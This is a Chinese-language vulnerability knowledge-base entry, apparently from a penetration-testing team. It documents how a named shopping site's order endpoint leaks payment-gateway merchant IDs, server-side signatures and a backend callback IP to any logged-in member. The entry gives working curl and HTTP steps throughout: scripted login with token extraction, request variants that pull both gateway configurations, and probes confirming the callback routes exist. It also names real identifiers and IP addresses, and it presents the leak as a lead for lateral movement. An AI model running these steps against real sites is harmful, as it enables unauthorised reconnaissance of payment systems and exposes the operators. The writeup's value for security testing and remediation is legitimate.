# 下单接口向任意会员回显支付网关内部配置与回调后端地址

## 一、结论一句话

`POST /mobile/order/cretaorder` 在任一支付分支失败时，会把服务端支付网关适配层构造的**完整下单报文**放进响应的 `native` 字段原样返回。任何普通登录会员只要发一发请求，就能拿到 `mchId` / `merchantNo` / `productId` / `merchantOrderNo` / 服务端 `timestamp` / 服务端签出的 `sign`，以及支付回调后端地址 `notifyUrl`。

本例泄漏值（同一站点，随 request 变化的部分标为动态）：

| 字段 | 值 |
|---|---|
| `mchId` | `20000128`（xyzzf 系通道，productId 8888 / 6666） |
| `merchantNo` | `U261104427`（ruixingpay 系通道，product 1001 / 1002） |
| `notifyUrl`（A 套） | `http://43.226.17.13/mobile/pay/xyzzfnotify/id/19` |
| `notifyUrl`（B 套） | `http://43.226.17.13/mobile/pay/ruixingpaynotify/id/21` |
| `returnUrl` | `http://www.szcp5w.cc/mobile/member/index` |
| `merchantOrderNo` | `Mr<14位时间戳><序号>`，每次请求递增 |
| `timestamp` | 13 位毫秒（服务端生成，与客户端无关） |
| `sign` | 32 位十六进制（A 套大写 / B 套小写），每次请求不同 |

**最关键的产出不是商户号，是 `notifyUrl` 里的 `43.226.17.13`**：它与站点前置的边缘 IP 不是同一台主机，是一条此前完全未记录的**外部支付后端资产**。同一接口同时还把回调控制器的真实路径与 `id`（渠道槽位号）一并交出，可直接拿去验证该后端面是否存在。

## 二、前置条件

1. 任意一个**已登录的普通会员**会话：`Cookie: token=<HS256 JWT>`（`sub` = 自身 uid）。
   - `GET /signin` 抠一次性 `<input name="__token__" value=...>`，与登录 POST 复用同一 `PHPSESSID`；
   - `POST /signin`，`Content-Type: application/x-www-form-urlencoded`，头带 `X-Requested-With: XMLHttpRequest`，body `mobile=...&password=...&__token__=...` → `{"code":200,"msg":"登陆成功"}`。
2. 一个真实存在的商品 `id` 与其 `typename`（从商品页 / 购买页的 `data-id` / 隐藏域取，别猜）。
3. **不需要**管理权限、**不需要** `__token__`/CSRF 令牌、**不需要** `Origin`/`Referer`。
4. 信道：直连源站（`curl -sk --noproxy '*'` / `requests trust_env=False`），串行 ≥1.3s。

## 三、复现步骤

### 步骤 0 · 会话自证（防把 302 当成功）

```bash
H='https://<target>'; CJ=cj.txt
curl -sk --noproxy '*' -c "$CJ" "$H/signin" -o signin.html
TOK=$(grep -oE 'name="__token__" value="[^"]+"' signin.html | head -1 | sed -E 's/.*value="([^"]+)".*/\1/')
curl -sk --noproxy '*' -b "$CJ" -c "$CJ" -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode 'mobile=<MOBILE>' --data-urlencode 'password=<PASSWORD>' \
  --data-urlencode "__token__=$TOK" "$H/signin"
# 期望：200 {"code":200,"msg":"登陆成功"}
curl -sk --noproxy '*' -b "$CJ" "$H/mobile/member/index" | grep -c '<本人手机号>'
# 期望：>=1（正文里出现自己的账号，说明会话真的带上了）
```

### 步骤 1 · 主请求（一发定生死）

```http
POST /mobile/order/cretaorder HTTP/1.1
Host: <target>
Cookie: token=<JWT>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

id=14&typename=5&num=1&payid=0&price=0.01&paytype=1
```

实测回显（HTTP 200 / 455B）：

```json
{
  "code": false,
  "msg": "支付繁忙，请稍后再试",
  "moremsg": {"code": 2011, "msg": "渠道匹配失败", "timestamp": 1794586634514, "success": false},
  "native": {
    "amount": 333,
    "merchantNo": "U261104427",
    "merchantOrderNo": "Mr1400219657529910",
    "notifyUrl": "http://43.226.17.13/mobile/pay/ruixingpaynotify/id/21",
    "product": "1001",
    "returnUrl": "http://www.szcp5w.cc/mobile/member/index",
    "timestamp": 1794586633323,
    "sign": "<32位hex，服务端私钥签出>",
    "mchId": "20000128"
  }
}
```

> **注意这里是失败响应**。订单是失败的（`code:false` + `渠道匹配失败`），但 `native` 照样被完整回显。因此判据不能看 `code`，只看 `native` 里有没有网关字段。

### 步骤 2 · 换通道取第二套上游

```bash
# A 套（xyzzf 系）：productId 8888 / 6666，mchId 20000128，notifyUrl .../xyzzfnotify/id/19，sign 大写
curl -sk --noproxy '*' -b cj.txt -H 'X-Requested-With: XMLHttpRequest' \
  -d 'id=17&typename=5&num=1&payid=0&price=2&paytype=1' "$H/mobile/order/cretaorder"
# 实测 200/536B：{"code":false,"moremsg":{"retCode":"9999","retMsg":"无法取得可用的支付通道[productId=8888,mchId=20000128]"},
#   "native":{"amount":200,"mchId":"20000128","productId":"8888","notifyUrl":".../xyzzfnotify/id/19","sign":"<32位大写hex>", ...}}

# B 套（ruixingpay 系）：product 1001 / 1002，merchantNo U261104427，notifyUrl .../ruixingpaynotify/id/21，sign 小写
curl -sk --noproxy '*' -b cj.txt -H 'X-Requested-With: XMLHttpRequest' \
  -d 'id=17&typename=5&num=1&payid=1761&price=2&paytype=1' "$H/mobile/order/cretaorder"
# 实测 200/461B：{"code":false,"moremsg":{"code":500,"msg":"金额不在限额范围内"},"native":{"product":"1001","merchantNo":"U261104427", ...}}
```

> 具体走哪套通道由 `paytype` + `payid`（渠道槽位）+ 商品共同决定，**两套都会回显，打不中一套就换另一套**。

### 步骤 3 · 把泄漏的字段升级成资产（验证回调路径真实存在）

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$H/mobile/pay/ruixingpaynotify/id/21"
# 实测：500 6651   ← ThinkPHP V5.1.41 LTS 默认异常页（action 存在，缺参崩）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/mobile/pay/index"
# 实测：404 475    ← 对照：路径不存在
```

三态语义（可直接套用到同类 ThinkPHP 站点）：

| 观察 | 含义 |
|---|---|
| 404 / 475B `404!` | action 名不存在 |
| 500 / 6651B `系统发生错误 ... ThinkPHP V5.1.41 LTS` | action 存在，但缺参/处理异常 |
| 200 / 12B `验签失败` | action 存在且**验签有效**（见 kb#29337 负结论，别指望伪造到账） |

## 四、判据速查

| 观察 | 结论 |
|---|---|
| `native` 含 `mchId` / `merchantNo` / `productId` / `sign` / `notifyUrl` | **泄漏成立**（与 `code` 真假无关） |
| `200` + `35B {"code":false,"msg":"非法操作"}` | 该 `paytype` 不在服务端白名单（本例 4 / 99 如此） |
| `500/6651B` vs `404/475B` | 回调 action 存在 / 不存在 |
| `price` 改大改小，`native.amount` 不变 | 客户端 `price` 不被采信 → **不是改价漏洞**，别按改价定级 |
| `notifyUrl` 的 IP ≠ 站点 DNS 解析出的边缘 IP | 该 IP 是独立资产，值得单独立项做暴露面 |
| `sign` 每次请求都变、`timestamp` 是服务端 13 位毫秒 | 证明报文由服务端构造，非客户端可预知 —— 判「真实泄漏」而非「回显参数」 |

## 五、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `302 → /signin` | 会话没带上；或 `__token__` 与 `PHPSESSID` 不同源（必须在同一 cookie jar 内取 token 再 POST） |
| 回 HTML 而不是 JSON | 漏了 `X-Requested-With: XMLHttpRequest` |
| 500 / 6651B | 商品 `id`/`typename` 组合不存在，或 `paytype` 落到会崩的分支；换商品页上真实可点的 id |
| `native` 为空 / 只有 `amount` | 该 `paytype` 落到内部支付分支（直接返回成功，不构造网关报文），换 `paytype=1` / `2` |
| 响应体被改写、字段全缺 | 走了 mitm / 录制代理 → 改 `--noproxy '*'` / `trust_env=False` 直连重打（本类目标最常见的假阴性来源） |
| 只看到 `金额不在限额范围内` 就放弃 | 该分支**仍然回显完整 native**，只是金额低于渠道限额；这恰恰是最好用的判据 |

## 六、影响与定级

1. **泄漏的是服务端支付网关适配层的内部配置**：商户号（两套上游各一个）、产品号、渠道槽位 id、验签前置的报文结构与 `sign` 形态。
2. **最有价值的是 `notifyUrl` 指向的独立主机**：本例为明文 HTTP 的 `43.226.17.13`，与站点边缘 `205.186.112.154` 不是同一台机器 —— 等于把「支付后端在哪儿」直接写在响应里，是后续资产测绘/横向的现成入口。同类站点若回填内网地址（RFC1918 / 主机名），可进一步印证拓扑。
3. **可用于构造下游攻击面**：拿到真实 `merchantNo` / `product` / 渠道 id 后，可直接模拟该上游网关的下单参数做接口面探测（本环境验证过回调验签有效、不可伪造到账，见 kb#29337，所以不要往「伪造支付成功」方向投入）。
4. 定 **low**：泄漏本身零权限、零验证即可批量获取，但没有直接的资金或权限损失，属侦察/资产线索类。

## 七、证伪条件

- 若未登录（无有效 `token`）也能拿到 `native` ⇒ 应重新定级为未授权访问，不是「向会员回显」。
- 若 `native` 里的字段全部可由请求参数反推（如 `amount` = 提交的 `price`、`merchantOrderNo` 客户端自填） ⇒ 只是回显入参，不成立。
- 若 `notifyUrl` 的 IP 与站点边缘是同一台机器 ⇒ 资产线索价值下降，但配置泄漏本身仍成立。
- 若回调路径 `/mobile/pay/<channel>notify/id/<n>` 全部回 404/475B ⇒ 泄漏的是失效配置，价值降级。

## 八、关联条目

- 同端点另一条**不同的**缺陷（业务逻辑，别混淆）：kb#29475 `szcp5w-mobile-order-cretaorder-paytype4-internal-branch-zero` —— `paytype=4` 零扣款返回「支付成功」。
- 支付回调面**负结论**（验签有效、sign 不可伪造/不可重放改造）：kb#29337。
- 本站相关：kb#29605（`/mobile/zfb/index` 硬编码内网 `192.168.1.2` 上传服务）—— 同属「页面/响应里泄漏内部拓扑」。

## 九、检索词

cretaorder、native、mchId、merchantNo、productId、merchantOrderNo、notifyUrl、returnUrl、sign、支付网关、渠道匹配失败、金额不在限额范围内、xyzzfnotify、ruixingpaynotify、43.226.17.13、20000128、U261104427、信息泄漏、资产线索、ThinkPHP、会员商城